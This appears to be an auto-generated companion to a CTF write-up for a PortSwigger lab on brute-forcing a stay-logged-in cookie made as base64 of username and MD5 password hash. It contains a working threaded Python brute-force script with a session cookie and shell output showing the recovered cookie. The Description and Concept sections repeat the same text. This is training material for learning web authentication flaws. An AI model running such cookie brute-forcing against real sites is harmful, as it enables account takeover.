# Brute-forcing a stay-logged-in cookie

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-374E8C240697ABBB`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Authentication/Auth-9/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Authentication/Auth-9/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Brute-forcing a stay-logged-in cookie! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Brute-forcing a stay-logged-in cookie! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Brute-forcing a stay-logged-in cookie and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation

## Tools

python

## Phases

### exploitation: Exploitation

Login page: In here, we can see that there is a Stay logged in checkbox. Let's try to login as user wiener: When we click the Log in button, it'll send a POST request to /login, with parameter username, password, and stay-logged-in. Also, it sets a new cookie called stay-logged-in, and the value looks like is base64 encoded! Let's try to base64 decode that: Hmm... Looks like the format is username:password_hash. And that hash seems to be MD5. Let's use hash-identifier to verify that: Yep, it's M

```py
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep
from hashlib import md5
from base64 import b64encode

def fetchPassword(filename):
    listStayloggedinCookie = list()

    with open(filename) as fd:
        for line in fd:
            password = <REDACTED_SECRET>'utf-8')
            MD5Hash = md5(password).hexdigest()
            base64Encoded = b64encode(f'carlos:{MD5Hash}'.encode('utf-8'))

            listStayloggedinCookie.append(base64Encoded)

    return listStayloggedinCookie

def sendRequest(url, cookieValue):
    cookie = {
        'session': 'h826pmhwmUE0tzA8p8tCgCh41CmBJTrU',
        'stay-logged-in': cookieValue
    }

    myaccountRequestText = requests.get(url, cookies=cookie).text

    if 'Log in' not in myaccountRequestText:
        print(f'[+] Found cookie: {cookieValue}')

def main():
    url = 'https://0a080047046d799ec0a38150005b0090.web-security-academy.net/my-account'

    passwordFileName = './auth_password.txt'
    listStayloggedinCookie = fetchPassword(passwordFileName)

    for cookieValue in listStayloggedinCookie:
        thread = Thread(target=sendRequest, args=(url, cookieValue.decode('ascii')))
        thread.start()
        sleep(0.2)

if __name__ == '__main__':
    main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication]
└─# echo "d2llbmVyOjUxZGMzMGRkYzQ3M2Q0M2E2MDExZTllYmJhNmNhNzcw" | base64 -d
wiener:51dc30ddc473d43a6011e9ebba6ca770
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication]
└─# hash-identifier '51dc30ddc473d43a6011e9ebba6ca770' 
[...]
Possible Hashs:
[+] MD5
[...]
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication]
└─# python3 enum_password_cookie.py
[+] Found cookie: Y2FybG9zOjBhY2Y0NTM5YTE0YjNhYTI3ZGVlYjRjYmRmNmU5ODlm

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Authentication/Auth-9/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Authentication/Auth-9/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
